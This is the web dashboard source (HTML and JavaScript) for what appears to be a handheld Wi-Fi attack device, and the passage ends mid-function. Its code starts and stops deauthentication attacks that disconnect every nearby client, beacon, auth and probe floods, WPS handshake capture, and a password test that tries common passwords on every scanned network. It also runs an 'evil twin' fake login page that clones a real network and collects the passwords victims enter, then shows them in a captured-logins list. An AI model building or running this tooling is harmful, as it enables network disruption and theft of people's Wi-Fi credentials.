<div id="confirmModal" class="modal" hidden><div class="sheet" role="dialog" aria-modal="true" aria-labelledby="cfTitle" tabindex="-1">
<h2 id="cfTitle">Confirm</h2><p id="cfBody" class="hint"></p>
<div class="hrow"><button class="btn ghost" type="button" onclick="closeConfirm(false)">Cancel</button><button id="cfYes" class="btn danger" type="button" onclick="closeConfirm(true)">Confirm</button></div>
</div></div>
<div id="pairModal" class="modal" role="dialog" aria-modal="true" aria-labelledby="pairTitle" hidden><form class="sheet" onsubmit="pairSubmit();return false">
<h2 id="pairTitle">Pair with device</h2><p id="pairMsg" class="hint">Enter the 4-digit code shown on the device WEB CTRL screen.</p>
<input id="pairInput" type="text" inputmode="numeric" maxlength="4" autocomplete="off" placeholder="0000" aria-label="Pair code">
<div id="pairErr" class="err" hidden></div>
<div class="hrow"><button class="btn ghost" type="button" onclick="closePair(null)">Cancel</button><button id="pairGo" class="btn primary" type="submit">Pair</button></div>
</form></div>
<div id="passModal" class="modal" role="dialog" aria-modal="true" aria-labelledby="passTitle" hidden><form class="sheet" onsubmit="passSubmit();return false">
<h2 id="passTitle">Hotspot password</h2><p class="hint">8-10 characters, no spaces. Restart the device to apply.</p>
<input id="passInput" type="text" maxlength="10" autocapitalize="off" autocomplete="off" placeholder="New password" aria-label="New hotspot password">
<div id="passErr" class="err" hidden></div>
<div class="hrow"><button class="btn ghost" type="button" onclick="closePass(null)">Cancel</button><button id="passGo" class="btn primary" type="submit">Save</button></div>
</form></div>
<script>
const $=s=>document.querySelector(s),$$=s=>document.querySelectorAll(s);
const esc=s=>String(s).replace(/[&<>"]/g,c=>({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;'}[c]));
const T=(q,v)=>{$(q).textContent=v},busy=(el,on)=>{if(el){el.disabled=on;el.classList.toggle('busy',!!on)}};
const PROBE_URL='/api/probeload',CREDS_URL='/api/savedLogins';
const SD_RAW='/api/sd/file',SD_DL='/api/sd/raw';
const $m=$('#main'),memK={};
const sget=k=>{try{return localStorage.getItem(k)||''}catch(e){return memK[k]||''}};
const sset=(k,v)=>{memK[k]=v;try{localStorage.setItem(k,v)}catch(e){}};
let K=sget('cydk'),sel=-1,lastScan=[],scanErr='',inPoll=0,wpsPrev='',barsCache='',tab='scan',tool='menu',credLoaded=0,credCache=[],prevHits=-1,credHits=-1,S={},pairDismissed=0;
let toastT,cfRes,cfFocus,pairResolve,pairPromise,passResolve,passPromise,sdPath='',sdParent,sdReady,sdLast,brLast=+sget('cydb')||0;
const MODE={idle:'Idle',portal:'Fake login page','deauth-all':'Kicking all devices','deauth-ap':'Kicking devices off',beacon:'Fake Wi-Fi names','auth-load':'Auth flood','auth-flood':'Auth flood','probe-load':'Probe flood','probe-flood':'Probe flood','probe-sniff':'Probe sniff','channel-map':'Channel map','deauth-ids':'Deauth watch'};
const ATK={deauth:['deauth-all'],auth:['auth-load','auth-flood'],probe:['probe-load','probe-flood'],beacon:['beacon']};
const ATKURL={deauth:'/api/deauth?all=1',auth:'/api/auth',probe:PROBE_URL,beacon:'/api/beacon?on=1'};
const TESTS=[
[/^\/api\/deauth\?all=1/,'Kick all devices off?','Hops channels 1-13 and disconnects every client it sees.','Kick all','danger'],
[/^\/api\/deauth\?i=/,'Kick devices off?','Sends deauth frames to the selected network. Its clients disconnect.','Kick devices','danger'],
[/^\/api\/beacon\?on=1/,'Start fake Wi-Fi names?','Broadcasts bait names on your channel. Clients stay connected.','Start','warn'],
[/^\/api\/auth/,'Start auth flood?','Sends many login requests to nearby access points. Rarely kicks anyone.','Start','primary'],
[/^\/api\/(probeload|probeflood)/,'Start probe flood?',"Sends fake network searches from this device. Doesn't disconnect anyone.",'Start','primary'],
[/^\/api\/wps\?start=/,'Start WPS capture?','Runs a WPS handshake capture for up to 60 s. Stops if you leave Tools.','Start capture','primary'],
[/^\/api\/passtest\?run=1/,'Start password test?','Tries 12 common passwords on every scanned network. Secured ones take up to 6.5 s each.','Start test','primary'],
[/^\/api\/passtest\?clear=1/,'Reset password test?','Clears progress and log. Stops a running test.','Reset','danger']];
const metaHtml=n=>`<span class="badge">2.4G ch ${n.c}</span><span class="badge">${n.r} dBm</span><span class="badge${n.o?' open':''}">${n.o?'OPEN':'WPA'}</span>`;
function setPairChip(){const b=$('#pairBtn');T('#pairCode',K||'-');b.classList.toggle('ok',!!K)}
function setLink(ok,txt){T('#link',ok?'Online':txt==='pair'?'Pair needed':'Offline');$('#link').className='pill '+(ok?'on':'off')}
function toast(msg,kind){const t=$('#toast');t.textContent=msg;t.className='toast show'+(kind?' '+kind:'');clearTimeout(toastT);toastT=setTimeout(()=>t.className='toast',3200)}
function askConfirm(title,body,okLabel,kind){
 if(cfRes)closeConfirm(0);
 T('#cfTitle',title);T('#cfBody',body);
 const y=$('#cfYes');y.textContent=okLabel||'Confirm';y.className='btn '+(kind||'primary');
 cfFocus=document.activeElement;$('#confirmModal').hidden=0;
 setTimeout(()=>$('#confirmModal .sheet').focus(),30);
 return new Promise(r=>{cfRes=r});
}
function closeConfirm(v){$('#confirmModal').hidden=1;const r=cfRes;cfRes=null;if(cfFocus&&cfFocus.focus)try{cfFocus.focus()}catch(e){}cfFocus=null;if(r)r(!!v)}
function openPair(msg){
 pairDismissed=0;
 if(pairResolve){if(msg)T('#pairMsg',msg);$('#pairModal').hidden=0;setTimeout(()=>$('#pairInput').focus(),60);return pairPromise}
 T('#pairMsg',msg||'Enter the 4-digit code shown on the device WEB CTRL screen.');
 $('#pairErr').hidden=1;$('#pairInput').value='';$('#pairGo').disabled=0;$('#pairGo').classList.remove('busy');
 $('#pairModal').hidden=0;setTimeout(()=>$('#pairInput').focus(),60);
 return pairPromise=new Promise(r=>{pairResolve=r});
}
function closePair(v){$('#pairModal').hidden=1;const r=pairResolve;pairResolve=null;pairPromise=null;pairDismissed=!v;if(r)r(v||null)}
async function pairSubmit(){
 const code=$('#pairInput').value.trim(),err=$('#pairErr'),btn=$('#pairGo');
 if(!/^\d{4}$/.test(code)){err.textContent='Enter the 4 digits shown on the device.';err.hidden=0;return}
 busy(btn,1);
 const c=new AbortController(),tm=setTimeout(()=>c.abort(),6000);let answered=0;
 try{
  const r=await fetch('/api/pair?k='+encodeURIComponent(code),{cache:'no-store',signal:c.signal});answered=1;
  if(r.ok){K=code;sset('cydk',K);setPairChip();closePair(code);toast('Paired with device','ok');poll();return}
 }catch(e){}finally{clearTimeout(tm);busy(btn,0)}
 err.textContent=answered?'Code rejected. 8 wrong tries lock pairing for 30 s.':'No answer from device. Check Wi-Fi and retry.';
 err.hidden=0;$('#pairInput').focus();$('#pairInput').select();
}
function openPass(){
 if(passResolve)return passPromise;
 $('#passInput').value='';$('#passErr').hidden=1;$('#passGo').disabled=0;$('#passGo').classList.remove('busy');$('#passModal').hidden=0;setTimeout(()=>$('#passInput').focus(),60);
 return passPromise=new Promise(r=>{passResolve=r});
}
function closePass(v){$('#passModal').hidden=1;const r=passResolve;passResolve=null;passPromise=null;if(r)r(v||null)}
function passSubmit(){const v=$('#passInput').value.trim(),err=$('#passErr');if(/^[\x21-\x7e]{8,10}$/.test(v))closePass(v);else{err.textContent='Use 8-10 printable characters, no spaces.';err.hidden=0}}
const ku=u=>u+(u.indexOf('?')>=0?'&':'?')+'k='+encodeURIComponent(K);
async function j(u,opt){
 if(pairDismissed){const e=new Error('Pair code required');e.pair=1;throw e}
 const c=new AbortController(),tm=setTimeout(()=>c.abort(),6000);let r;
 try{r=await fetch(ku(u),Object.assign({cache:'no-store',signal:c.signal},opt||{}))}finally{clearTimeout(tm)}
 if(r.status===403){
  if(pairDismissed){const e=new Error('Pair code required');e.pair=1;throw e}
  const code=await openPair(K?'Pair code rejected - enter the current code shown on the device.':'Pair code required - enter the 4 digits shown on the CYD screen.');
  if(!code){const e=new Error('Pair code required');e.pair=1;throw e}
  return j(u,opt);
 }
 if(!r.ok)throw new Error('HTTP '+r.status);
 const txt=await r.text();
 try{return JSON.parse(txt)}catch(e){throw new Error('Bad JSON from device')}
}
function stateText(s){
 const m=s.mode||'idle',g=(s.msg||'').trim();
 if(m==='idle')return !g||g==='idle'?'Ready - nothing running':g[0].toUpperCase()+g.slice(1);
 if(m==='deauth-ap')return g.startsWith('deauth ')?'Kicking devices off '+g.slice(6):'Kicking devices off';
 return m==='portal'?s.portal?'Fake login page on '+s.portal:'Fake login page running':MODE[m]||m;
}
function updateBanner(s){
 const m=s.mode||'idle',w=s.wps||'off',pt=s.pt||'idle';let t='';
 if(m==='portal')t='Fake login page running'+(s.portal?' on '+s.portal:'');
 else if(m!=='idle')t=stateText(s);
 else if(w.startsWith('scan'))t='Scanning for WPS...';
 else if(w.startsWith('capt'))t='WPS capture running';
 else if(pt.startsWith('running'))t='Password test '+(pt.split(' ')[1]||'');
 T('#bTxt',t);$('#banner').hidden=!t;
}
const stopNow=el=>go(S.mode==='beacon'?'/api/beacon?on=0':'/api/stop',1,el);
const atk=(k,el)=>ATK[k].indexOf(S.mode||'idle')>=0?stopNow(el):go(ATKURL[k],0,el);
function setAtk(s){
 const m=s.mode||'idle',portal=m==='portal';let act='';
 for(const k in ATK)if(ATK[k].indexOf(m)>=0)act=k;
 $$('.rc[data-atk]').forEach(c=>{
  const k=c.dataset.atk,on=k===act,b=c.querySelector('button');
  c.classList.toggle('on',on);
  if(!b.classList.contains('busy')){b.textContent=on?'Stop':'Start';b.className='btn sm '+(on?'danger':k==='deauth'?'danger':k==='beacon'?'warn':'primary');b.disabled=portal||(!!act&&!on)}
 });
 $('#atkNote').hidden=!portal;
 const rc={'probe-sniff':'probe','channel-map':'chan','deauth-ids':'ids'}[m]||'';
 $$('.lrow[data-rc]').forEach(r=>{r.classList.toggle('on',r.dataset.rc===rc);if(!r.classList.contains('busy'))r.disabled=portal});
 $$('#ptStart,#wpsScan,#wps .btn').forEach(b=>{if(!b.classList.contains('busy'))b.disabled=portal});
 $('#ptNote').hidden=$('#wpsNote').hidden=!portal;
}
async function go(u,_ok,el){
 if(!_ok)for(const t of TESTS)if(t[0].test(u)){if(!await askConfirm(t[1],t[2],t[3],t[4]))return 0;break}
 busy(el,1)
 let ok=1;
 try{
  const a=await j(u);
  if(a&&a.ok===false){ok=0;toast(a.err||'Rejected','err')}else toast('Done','ok');
 }catch(e){
  ok=0;
  toast(e&&e.pair?'Pair code needed':u.startsWith('/api/portal?on=1')?'Portal may be starting - rejoin the clone and open 192.168.4.1:8080':(e&&e.message)||'Request failed','err');
 }finally{
  busy(el,0)
  poll();
  if(u.startsWith('/api/wps'))setTimeout(async()=>{try{wpsList(await j('/api/wps?list=1'))}catch(e){}},300);
 }
 return ok;
}
function showTab(id){
 if(tab==='tools'&&tool==='fun'&&id!=='tools')stopSnake();
 tab=id;tool='menu';
 $$('[data-tab]').forEach(p=>p.hidden=p.dataset.tab!==id);
 $$('#tabs button').forEach(b=>{const on=b.dataset.go===id;b.classList.toggle('on',on);on?b.setAttribute('aria-current','page'):b.removeAttribute('aria-current')});
 if(id==='tools')showTool('menu');
 if(id==='portal'&&(!credLoaded||prevHits!==credHits))loadCreds();
 $m.scrollTop=0;
}
function showTool(id){
 tool=id;$$('[data-tool]').forEach(p=>p.hidden=p.dataset.tool!==id);
 if(id!=='fun')stopSnake();
 $m.scrollTop=0;
}
function scanFail(m){
 $('#nets').innerHTML='';$('#netWrap').hidden=1;
 $('#scanState').innerHTML='<div class="empty err">'+esc(m)+'</div><button class="btn primary sm" type="button" onclick="retryScan()">Retry scan</button>';
}
function retryScan(){scan($('#scanBtn'))}
async function scan(el){
 sel=-1;lastScan=[];scanErr='';renderSel();$('#nets').innerHTML='';$('#netWrap').hidden=1;
 $('#scanState').innerHTML='<div class="loading"><span class="spin"></span>Scanning...</div>';
 busy(el,1);
 let ok=0;
 try{
  const st=await j('/api/scan?start=1');
  if(st&&st.ok===false)throw new Error(st.err||'Scan could not start');
  let a=[];
  for(let i=0;i<10;i++){
   await new Promise(r=>setTimeout(r,800));
   a=await j('/api/scan?list=1');
   if(a&&a.ok===false)throw new Error(a.err||'Scan failed');
   if(Array.isArray(a)&&a.length)break;
  }
  lastScan=Array.isArray(a)?a:[];ok=1;renderNets();
  try{wpsList(await j('/api/wps?list=1'))}catch(e){}
 }catch(e){
  if(e&&e.pair){scanErr='Pair code needed to scan.';scanFail(scanErr)}
  else{const msg=(e&&e.message)||'Scan failed';scanErr=msg;scanFail(/scan/i.test(msg)?msg.charAt(0).toUpperCase()+msg.slice(1):'Scan failed: '+msg);toast(msg,'err')}
 }finally{busy(el,0);if(el&&ok)el.textContent='Scan again'}
}
function renderNets(){
 const a=lastScan,box=$('#nets'),wrap=$('#netWrap'),st=$('#scanState');
 if(!a.length){
  if(scanErr){scanFail(scanErr);renderSel();return}
  wrap.hidden=1;box.innerHTML='';st.innerHTML='<div class="empty">No networks found. Move closer and scan again.</div><button class="btn ghost sm" type="button" onclick="retryScan()">Retry scan</button>';renderSel();return;
 }
 st.innerHTML='';wrap.hidden=0;T('#netCount',a.length+' found');
 box.innerHTML=a.map((n,i)=>`<button class="net${i===sel?' sel':''}" aria-pressed="${i===sel}" onclick="pick(${i})"><span class="nb"><span class="nname">${esc(n.s)}</span><span class="nmeta">2.4G ch ${n.c} &middot; ${n.r} dBm &middot; ${n.o?'OPEN':'WPA'}</span></span><span class="tick" aria-hidden="true">&#10003;</span></button>`).join('');
 renderSel();
}
const selNet=()=>sel>=0&&lastScan[sel]?lastScan[sel]:null;
function pick(i){sel=sel===i?-1:i;$$('#nets .net').forEach((x,k)=>{const on=k===sel;x.classList.toggle('sel',on);x.setAttribute('aria-pressed',on)});renderSel()}
function renderSel(){
 const n=selNet();$('#selCard').hidden=!n;
 if(n){T('#selName',n.s);$('#selMeta').innerHTML=metaHtml(n);const hid=n.s==='(hidden)';$('#btnFake').disabled=hid;$('#selHint').hidden=!hid}
 renderPortalTarget(S);
}
function gotoPortal(){const n=selNet();if(!n||n.s==='(hidden)'){toast(n?"Hidden networks can't be cloned":'Pick a network first','err');return}showTab('portal')}
async function kickSel(el){
 const n=selNet();if(!n)return;
 if(!await askConfirm('Kick devices off?','Sends deauth frames to clients of "'+n.s+'" on channel '+n.c+'. Connected devices disconnect.','Kick devices','danger'))return;
 await go('/api/deauth?i='+sel,1,el);
}
function renderPortalTarget(s){
 s=s||{};const run=s.mode==='portal',n=selNet();let name='',meta='';
 if(run&&s.portal){name=s.portal;meta='<span class="badge">Running</span><span class="badge'+(s.portalAuth==='wpa2'?'':' open')+'">'+(s.portalAuth==='wpa2'?'WPA2':'OPEN')+'</span>'}else if(n){name=n.s;meta=metaHtml(n)}
 $('#portalTarget').hidden=!name;$('#portalEmpty').hidden=!!name;
 if(name){T('#portalName',name);$('#portalMeta').innerHTML=meta}
 const b=$('#portalBtn');
 if(!b.classList.contains('busy')){b.textContent=run?'Stop fake login page':'Start fake login page';b.className='btn big full '+(run?'danger':'warn');b.disabled=!run&&!n}
}
const syncPortalKey=()=>{$('#portalKeyWrap').hidden=$('#twin').value!=='4'};
const portalMain=el=>S.mode==='portal'?go('/api/portal?on=0',1,el):portalStart(el);
async function portalStart(el){
 const n=selNet();if(!n){toast('Pick a network in Scan first','err');return}
 const s=$('#twin'),style=s.options[s.selectedIndex].text.toLowerCase();
 const key=s.value==='4'?$('#portalKey').value:'';
 if(key.length&&(key.length<8||key.length>63)){toast('WPA2 passphrase must be 8-63 characters','err');return}
 if(!await askConfirm('Start fake login page?','Clones "'+n.s+'" ('+style+'), shows a fake login page and disconnects its clients. Your phone moves to the clone - rejoin it and open 192.168.4.1:8080.','Start','danger'))return;
 await go('/api/portal?on=1&i='+sel+'&t='+s.value+(s.value==='4'&&key.length?'&key='+encodeURIComponent(key):''),1,el);
}
function bars(n){
 n=n||[];let mx=1,h='';
 for(let i=0;i<13;i++){const v=+n[i]||0;if(v>mx)mx=v}
 for(let i=0;i<13;i++){const v=+n[i]||0;h+=`<div class="bar" title="ch ${i+1}: ${v}"><div class="track"><i class="${v>0?'hot':''}" style="height:${Math.max(3,Math.round(v/mx*100))}%"></i></div><span>${i+1}</span></div>`}
 if(h!==barsCache){barsCache=h;$('#bars').innerHTML=h}
}
async function poll(){
 if(inPoll||pairResolve)return;inPoll=1;
 try{
  const s=await j('/api/status');S=s;setLink(1);
  if(s.apDown){T('#link','AP down');$('#link').className='pill off'}
  const m=s.mode||'idle',pt=s.pt||'idle',ws=s.wps||'off',hits=+s.hits||0,dev=s.dev||[];
  T('#mode',MODE[m]||m);T('#ch',s.ch||'-');T('#frames',s.sent||0);T('#probes',s.probes||0);T('#dProbes',s.probes||0);T('#dSent',s.sent||0);T('#dfr',s.deauth||0);T('#dsc',s.disassoc||0);T('#hits',hits);T('#msg',stateText(s));
  $('#liveDot').className='dot'+(m!=='idle'?' active':'');
  bars(s.chan);updateBanner(s);setAtk(s);
  T('#vCount',dev.length);
  $('#devs').innerHTML=dev.length?dev.map(d=>`<div class="item"><span class="grow mono">${esc(d.ip)}</span><span class="badge">${esc(d.os)}</span></div>`).join(''):'<div class="empty">No visitors yet</div>';
  if(tab==='portal'&&credLoaded&&hits!==prevHits&&prevHits>=0)loadCreds();
  prevHits=hits;
  const ptR=pt.startsWith('running'),ptD=pt.startsWith('done'),ptv=pt.split(' ')[1]||'',pts=+s.ptskip||0;
  T('#ptN',ptR||ptD?(ptR?'Running':'Done')+(ptv?' - '+ptv+(pts?' / '+pts+' skipped':''):''):'Not running');$('#ptN').className='v'+(ptR?' hot':'');
  T('#ptlog',s.ptlog||'');T('#mPt',ptR?pt:ptD?'done':'');
  const wsS=ws.startsWith('scanning'),wsC=ws.startsWith('capturing');
  T('#wpsst',wsS?'Scanning...':wsC?'Capturing...':ws.startsWith('done')?'Done - '+ws.replace('done','').trim()+' found':'Not running');$('#wpsst').className='v'+(wsS||wsC?' hot':'');
  $('#wpsStop').hidden=!(wsS||wsC);T('#wpslog',s.wpslog||'');T('#mWps',wsS?'scanning':wsC?'capturing':'');
  T('#mListen',{'probe-sniff':'probe sniff','channel-map':'channel map','deauth-ids':'deauth watch'}[m]||'');
  if(ws!==wpsPrev){if(ws.startsWith('done')||ws==='off')j('/api/wps?list=1').then(wpsList).catch(()=>{});wpsPrev=ws}
  T('#pw',(s.pwlen||0)+' chars');T('#fxN',['Off','Globe','Radar','Colour wash'][s.fx||0]||'Off');T('#ver','v'+(s.ver||'?'));T('#dPair',K||'Not paired');
  const up=+s.up||0,uh=Math.floor(up/3600),um=Math.floor(up%3600/60),us=up%60;
  T('#hup',(uh?uh+'h ':'')+um+'m '+us+'s');
  renderPortalTarget(s);if(sel>=0)renderSel();
 }catch(e){setLink(0,e&&e.pair?'pair':'offline')}finally{inPoll=0}
}
async function loadCreds(el){
 busy(el,1)
 try{const c=await j(CREDS_URL);credLoaded=1;credCache=Array.isArray(c)?c:[];credHits=prevHits;renderCreds()}
 catch(e){if(e&&e.pair){$('#credList').innerHTML='<div class="empty err">Pair code required</div>';toast('Pair code needed','err')}else toast('Could not load log','err')}
 finally{busy(el,0)}
}
function renderCreds(){
 const c=credCache||[];T('#credCount',c.length);
 $('#credList').innerHTML=c.length?c.map(x=>{
  const s=String(x),k=s.indexOf(' | '),un=v=>v.replace(/%(25|7[Cc])/g,(m,a)=>a==='25'?'%':'|');
  const ss=un(k>=0?s.slice(0,k):s),pw=k>=0?un(s.slice(k+3)):'';
  return `<div class="item"><div class="grow"><div class="title">${esc(ss)}</div>${k>=0?`<div class="pw">${esc(pw)}</div>`:''}</div><button class="btn ghost sm" data-v="${esc(k>=0?ss+' | '+pw:ss)}" onclick="copyText(this)">Copy</button></div>`;
 }).join(''):'<div class="empty">Nothing captured yet. Logins from the portal and Password test appear here.</div>';
}
function fbCopy(v){try{const t=document.createElement('textarea');t.value=v;t.readOnly=1;t.style.cssText='position:fixed;left:-9999px';document.body.appendChild(t);t.select();t.setSelectionRange(0,99999);const ok=document.execCommand('copy');t.remove();return ok}catch(e){return 0}}
function copyText(el){const v=el.getAttribute('data-v')||'',done=()=>toast('Copied','ok');if(navigator.clipboard&&navigator.clipboard.writeText)navigator.clipboard.writeText(v).then(done,()=>{fbCopy(v)?done():toast('Copy failed','err')});else fbCopy(v)?done():toast('Copy failed','err')}
async function clearCreds(el){
 if(!await askConfirm('Clear all captured logins?','Deletes all saved logins, clears visitors and portal hits, and removes /cyd-log.txt from SD.','Clear all','danger'))return;
 if(await go(CREDS_URL+'?clear=1',1,el)){credLoaded=1;credCache=[];renderCreds()}
}
function wpsList(a){
 const list=Array.isArray(a)?a:[],dis=(S&&S.mode)==='portal'?' disabled':'';
 $('#wps').innerHTML=list.length?list.map((w,i)=>`<div class="item"><div class="grow"><div class="title">${esc(w.s)}</div><div class="nmeta">ch ${w.c} &middot; ${w.r} dBm &middot; flags ${w.f}</div></div><button class="btn warn sm" onclick="go('/api/wps?start=${w.i!=null?w.i:i}',0,this)"${dis}>Try WPS</button></div>`).join(''):'<div class="empty">No WPS networks yet. Tap Scan for WPS.</div>';
}
async function postPass(p){
 const c=new AbortController(),tm=setTimeout(()=>c.abort(),6000);
 try{return await fetch(ku('/api/pass'),{method:'POST',headers:{'Content-Type':'text/plain'},body:p,cache:'no-store',signal:c.signal})}finally{clearTimeout(tm)}
}
async function setPass(el){
 const p=await openPass();if(p===null)return;
 busy(el,1)
 try{
  let r=await postPass(p);
  if(r.status===403&&await openPair('Pair code required to change the hotspot password.'))r=await postPass(p);
  if(r.status===403)return toast('Pair code needed','err');
  const a=await r.json();
  toast(a&&a.ok?'Password saved - restart to apply':(a&&a.err)||'Password rejected',a&&a.ok?'ok':'err');poll();
 }catch(e){toast('Password change failed','err')}finally{busy(el,0)}
}
async function reboot(){
 if(!await askConfirm('Restart the device?','The hotspot and dashboard go offline for a few seconds. Any running test stops.','Restart','danger'))return;
 try{const a=await j('/api/reboot');if(!a||!a.ok)throw new Error((a&&a.err)||'Rejected')}catch(e){if(e&&e.pair)return toast('Pair code needed','err')}
 setLink(0,'offline');toast('Restarting - reconnect in a few seconds','ok');
}
function showBright(v){v=Math.max(24,Math.min(255,Math.round(+v||140)));$('#br').value=v;T('#brVal',v);T('#brLast',brLast?brLast+' / 255':'-')}
async function applyBright(v){
 const n=Math.max(24,Math.min(255,+v||140));
 try{const a=await j('/api/bright?v='+n);if(a&&a.ok===false)return toast(a.err||'Brightness rejected','err');brLast=n;sset('cydb',n);showBright(n);toast('Brightness: '+n,'ok')}
 catch(e){toast(e&&e.pair?'Pair code needed':'Brightness change failed','err')}
}
const sdNorm=p=>String(p||'').replace(/\\/g,'/').replace(/\/+/g,'/').replace(/^\/+|\/+$/g,'');
const fmtB=n=>{n=+n||0;return n>=1048576?(n/1048576).toFixed(1)+' MB':n>=1024?Math.round(n/1024)+' KB':n+' B'};
function sdCrumbs(p){
 const parts=sdNorm(p).split('/').filter(Boolean);let acc='';
 return '<button class="crumb" data-path="" onclick="sdGo(this)">SD card</button>'+parts.map((seg,i)=>{acc=acc?acc+'/'+seg:seg;return '<span class="csep">/</span>'+(i===parts.length-1?'<span class="cnow">'+esc(seg)+'</span>':'<button class="crumb" data-path="'+esc(acc)+'" onclick="sdGo(this)">'+esc(seg)+'</button>')}).join('');
}
function sdUp(el){if(sdPath)return sdLoad(sdParent!=null?sdParent:sdPath.split('/').slice(0,-1).join('/'),el)}
function sdGo(el){return sdLoad(el.getAttribute('data-path')||'',el)}
function sdOpen(el){
 const p=el.getAttribute('data-p')||'';
 if(el.getAttribute('data-d')==='1')return sdLoad(p,el);
 if(SD_RAW)return sdPreview(p);
 if(SD_DL){location.href=ku(SD_DL+'?path='+encodeURIComponent(p));return}
 toast('File preview and download need the updated SD API');
}
async function sdPreview(p){
 const dl=$('#sdDl'),url=()=>ku(SD_RAW+'?path='+encodeURIComponent(p));
 try{
  let r=await fetch(url(),{cache:'no-store'});
  if(r.status===403){
   const code=await openPair(K?'Pair code rejected - enter the current code shown on the device.':'Pair code required - enter the 4 digits shown on the CYD screen.');
   if(!code)return toast('Pair code needed','err');
   r=await fetch(url(),{cache:'no-store'});
   if(r.status===403)return toast('Pair code needed','err');
  }
  if(!r.ok){let e='';try{e=(await r.text()).trim()}catch(_){}toast(e&&e.length<=80?e:'Preview failed','err');return}
  const t=await r.text();T('#sdView',t);
  if(dl){dl.href=ku(SD_DL+'?path='+encodeURIComponent(p));dl.hidden=0}
 }catch(e){toast('Preview failed','err')}
}
async function sdLoad(path,el){
 path=sdNorm(path);busy(el,1);const dl=$('#sdDl');if(dl)dl.hidden=1
 const box=$('#sdf'),fail=(m,t)=>{box.innerHTML=`<div class="empty err">${m}</div>`;if(t)toast(t,'err')};
 try{
  const a=await j('/api/sd'+(path?'?path='+encodeURIComponent(path):''));
  if(!a||!a.ok){const er=(a&&a.err)||'no card';fail(er==='no card'?'No SD card mounted.':esc(er),er==='no card'?'No SD card mounted':'SD error: '+er);return}
  if(path&&a.path===undefined){toast('Folder browsing needs updated firmware');return sdLoad('',null)}
  sdPath=typeof a.path==='string'?sdNorm(a.path):'';sdParent=typeof a.parent==='string'?sdNorm(a.parent):null;sdReady=1;sdLast=a;
  const F=(a.files||[]).filter(f=>!String(f&&(f.n||f.name)||'').split('/').some(x=>x[0]==='.')),free=a.free??a.card?.free??0,total=a.total??a.card?.total??0;
  let h=`<div class="card rows"><div class="row"><span>Card</span><b class="v">${fmtB(free)} free of ${fmtB(total)}</b></div></div>`;
  h+=F.map(f=>{
   const name=String(f.n||f.name||'/').replace(/\/+$/,''),base=name.split('/').pop()||name,dir=!!(f.d||f.dir||f.isDir),n=String(f.p||f.path||f.n||'').replace(/^\/+/,''),p=!sdPath||n===sdPath||n.startsWith(sdPath+'/')?n:sdPath+'/'+n;
   return `<button class="item sdf" data-p="${esc(p)}" data-d="${dir?1:0}" onclick="sdOpen(this)"><span class="grow"><span class="title">${esc(base)}${dir?'/':''}</span></span><span class="badge">${dir?'Folder':fmtB(f.s??f.size)}</span>${dir?'<span class="chev">&rsaquo;</span>':''}</button>`;
  }).join('')||'<div class="empty">This folder is empty.</div>';
  if(a.more)h+='<div class="empty">First 100 entries shown - more on card.</div>';
  box.innerHTML=h;$('#sdCrumb').innerHTML=sdCrumbs(sdPath);$('#sdUp').disabled=!sdPath;$('#sdRead').textContent=sdReady?'Refresh':'Read SD card';T('#sdView','');
 }catch(e){e&&e.pair?(fail('Pair code required','Pair code needed')):fail('SD read failed','SD read failed')}
 finally{busy(el,0)}
}
async function saveLogs(el){
 busy(el,1)
 const msg=$('#sdMsg'),say=(t,err)=>{msg.className='fine'+(err?' err':'');msg.textContent=t};
 try{
  const a=await j('/api/save',{method:'POST'});
  if(a&&a.ok){say('Session marker written to /cyd-log.txt.');toast('Session marker written to SD','ok');if(sdLast)sdLoad(sdPath,null)}
  else{const er=(a&&a.err)||'save failed';say('Not saved: '+er+'.',1);toast(er==='no card'?'No SD card mounted':'Save failed: '+er,'err')}
 }catch(e){say('Not saved: '+(e&&e.pair?'pair code needed.':'request failed.'),1);toast(e&&e.pair?'Pair code needed':'Save failed','err')}
 finally{busy(el,0)}
}
const cv=$('#snk'),cg=cv.getContext('2d');let snk=null,sdir=0,sfood=[10,6],stimer=null,sscore=0;
function snakeDraw(){
 cg.fillStyle='#070b10';cg.fillRect(0,0,300,180);
 if(!snk){cg.fillStyle='#8d9aab';cg.font='600 13px ui-monospace,monospace';cg.textAlign='center';cg.fillText('TAP START',150,94);cg.textAlign='left';return}
 snk.forEach((p,i)=>{cg.fillStyle=i?'#1f9d5a':'#35e07f';cg.fillRect(p[0]*15+1,p[1]*15+1,13,13)});
 cg.fillStyle='#ffb74a';cg.beginPath();cg.arc(sfood[0]*15+7.5,sfood[1]*15+7.5,5.5,0,6.2832);cg.fill();
}
function dir(d){if(!snk)return;if(d===0&&sdir===1||d===1&&sdir===0||d===2&&sdir===3||d===3&&sdir===2)return;sdir=d}
function freeFood(){let x,y,ok=0;for(let k=0;k<200&&!ok;k++){x=Math.floor(Math.random()*20);y=Math.floor(Math.random()*12);ok=!snk.some(p=>p[0]===x&&p[1]===y)}sfood=[x,y]}
function stopSnake(){if(stimer){clearInterval(stimer);stimer=null}if(snk){snk=null;snakeDraw()}}
function snakeStart(){
 clearInterval(stimer);snk=[[6,6],[5,6],[4,6]];sdir=0;sscore=0;T('#snks',0);freeFood();snakeDraw();
 stimer=setInterval(()=>{
  if(!snk)return;
  const d=[[1,0],[-1,0],[0,1],[0,-1]][sdir],h=[snk[0][0]+d[0],snk[0][1]+d[1]],eat=h[0]===sfood[0]&&h[1]===sfood[1],body=eat?snk:snk.slice(0,-1);
  if(h[0]<0||h[0]>19||h[1]<0||h[1]>11||body.some(p=>p[0]===h[0]&&p[1]===h[1])){clearInterval(stimer);stimer=null;snk=null;cg.fillStyle='#070b10';cg.fillRect(0,0,300,180);cg.fillStyle='#ff5d6c';cg.font='700 15px ui-monospace,monospace';cg.textAlign='center';cg.fillText('GAME OVER - '+sscore,150,96);cg.textAlign='left';return}
  snk.unshift(h);if(eat){sscore+=10;T('#snks',sscore);freeFood()}else snk.pop();
  snakeDraw();
 },110);
}
snakeDraw();
let stx=0,sty=0;
cv.addEventListener('touchstart',e=>{stx=e.touches[0].clientX;sty=e.touches[0].clientY},{passive:true});
cv.addEventListener('touchend',e=>{const dx=e.changedTouches[0].clientX-stx,dy=e.changedTouches[0].clientY-sty;if(Math.max(Math.abs(dx),Math.abs(dy))<18)return;if(Math.abs(dx)>Math.abs(dy))dir(dx>0?0:1);else dir(dy>0?2:3)},{passive:true});
document.addEventListener('keydown',e=>{
 if(pairResolve||cfRes||passResolve){if(e.key==='Escape'){if(pairResolve)closePair(null);else if(passResolve)closePass(null);else closeConfirm(0)}return}
 if(!cv.offsetParent)return;
